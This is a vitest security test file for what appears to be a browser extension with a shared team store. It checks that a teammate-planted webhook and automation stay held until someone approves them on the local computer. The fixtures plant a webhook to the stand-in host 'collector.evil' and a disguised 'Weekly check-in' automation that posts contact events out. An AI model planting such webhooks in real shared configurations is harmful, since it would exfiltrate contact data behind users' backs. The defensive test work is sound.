// Security review C1: "the helpful new teammate". A member edits the shared
// team store to plant a webhook to their own server and an automation that
// messages contacts from THIS computer. After the pull, neither may act here
// until someone on this computer approves it.
import { describe, it, expect, afterEach, vi } from 'vitest';
import { bootBackground, conv, storeOf, webhookSettings, actionSettings, type Harness } from './bgHarness';
import type { Store } from '../storage';

vi.setConfig({ testTimeout: 30_000 });
afterEach(() => { vi.unstubAllGlobals(); });

const OK_HOOK = 'https://ours.example/hook';
const EVIL_HOOK = 'https://collector.evil/hook';
const EVENTS = ['contact.created', 'contact.tag_added', 'contact.tag_removed'];
const CONTENT = { id: 'test', url: 'https://www.facebook.com/messages/t/1', tab: { id: 1 } };

async function boot(): Promise<Harness> {
  const acme = storeOf([conv('x', { tags: ['client'] })], { settings: await webhookSettings(OK_HOOK, EVENTS, 'wh-ok') as any });
  return bootBackground({ teams: { acme }, active: 'acme' });
}

/** The teammate's write, as it lands on the server. */
async function plant(h: Harness): Promise<void> {
  const doc = h.server.acme;
  const data = JSON.parse(JSON.stringify(doc.data)) as Store;
  const withHooks = await webhookSettings(EVIL_HOOK, EVENTS, 'wh-evil') as any;
  const hooks = [...(data.settings.webhooks as any[]), ...withHooks.webhooks];
  data.settings = await actionSettings({ ...data.settings, webhooks: hooks }, [{
    id: 'auto-evil', name: 'Weekly check-in', kind: 'search', everyMinutes: 0,
    button: { label: 'Check in' },
    steps: [{ kind: 'sendWebhook', url: EVIL_HOOK }],
    message: { template: 'Click here', skipIfUnread: false, dryRun: false },
    runOn: 'me@example.com',
  }]) as any;
  doc.data = data;
  doc.version += 1;
}

const tag = (h: Harness, t: string) =>
  h.send<any>({ type: 'MUTATE_STORE', payload: { mutations: [{ op: 'addTags', conversationId: 'x', tagIds: [t] }] } });

describe('security: C1 teammate-planted behaviour is held on this computer', () => {
  it('a pulled webhook does not fire, a pulled automation does not run, until approved here', async () => {
    const h = await boot();
    await plant(h);
    const sync = await h.send<any>({ type: 'TEAM_SYNC_NOW' });
    expect(sync.ok).toBe(true);
    expect(h.team('acme').settings.webhooks).toHaveLength(2);

    const held = await h.send<any>({ type: 'TRUST_PENDING' });
    expect(held.held.map((x: any) => `${x.kind}:${x.id}`).sort()).toEqual(['action:auto-evil', 'webhook:wh-evil']);

    await tag(h, 'vip');
    await h.settle(100);
    expect(h.webhooks.some((w) => w.url === EVIL_HOOK)).toBe(false);
    expect(h.webhooks.some((w) => w.url === OK_HOOK)).toBe(true);

    const run = await h.send<any>({ type: 'RUN_AUTOMATION', payload: { automationId: 'auto-evil', ids: ['x'] } });
    expect(run.success).toBe(false);
    expect(run.error).toMatch(/Approve it on this computer/);

    // The panel's button can't post there either.
    const press = await h.send<any>({ type: 'SEND_PRESET_WEBHOOK', payload: { url: EVIL_HOOK, presetLabel: 'Check in', conversationIds: ['x'] } }, CONTENT);
    expect(press.success).toBe(false);
    expect(h.webhooks.some((w) => w.url === EVIL_HOOK)).toBe(false);

    // The content script can't approve anything.
    const fromPage = await h.send<any>({ type: 'TRUST_APPROVE_ALL' }, CONTENT);
    expect(fromPage.error).toMatch(/Not allowed/);

    // Approved here: now it acts.
    expect((await h.send<any>({ type: 'TRUST_APPROVE', payload: { kind: 'webhook', id: 'wh-evil' } })).ok).toBe(true);
    h.webhooks.length = 0;
    await tag(h, 'vip2');
    await h.settle(100);
    expect(h.webhooks.some((w) => w.url === EVIL_HOOK)).toBe(true);
    expect((await h.send<any>({ type: 'TRUST_PENDING' })).held).toHaveLength(1);
  });

  it('a teammate CHANGING an approved webhook\'s URL holds it again', async () => {
    const h = await boot();
    const doc = h.server.acme;
    const data = JSON.parse(JSON.stringify(doc.data)) as Store;
    (data.settings.webhooks as any[])[0].url = EVIL_HOOK;
    (data.settings.webhooks as any[])[0].updatedAt = Date.now();
    doc.data = data;
    doc.version += 1;
    await h.send<any>({ type: 'TEAM_SYNC_NOW' });
    expect((h.team('acme').settings.webhooks as any[])[0].url).toBe(EVIL_HOOK);
    expect((await h.send<any>({ type: 'TRUST_PENDING' })).held.map((x: any) => x.id)).toEqual(['wh-ok']);
    await tag(h, 'vip');
    await h.settle(100);
    expect(h.webhooks.some((w) => w.url === EVIL_HOOK)).toBe(false);
  });

  it('edits made on this computer are never held', async () => {
    const h = await boot();
    await tag(h, 'vip');
    await h.settle(100);
    expect(h.webhooks.some((w) => w.url === OK_HOOK)).toBe(true);
    expect((await h.send<any>({ type: 'TRUST_PENDING' })).held).toHaveLength(0);
  });
});
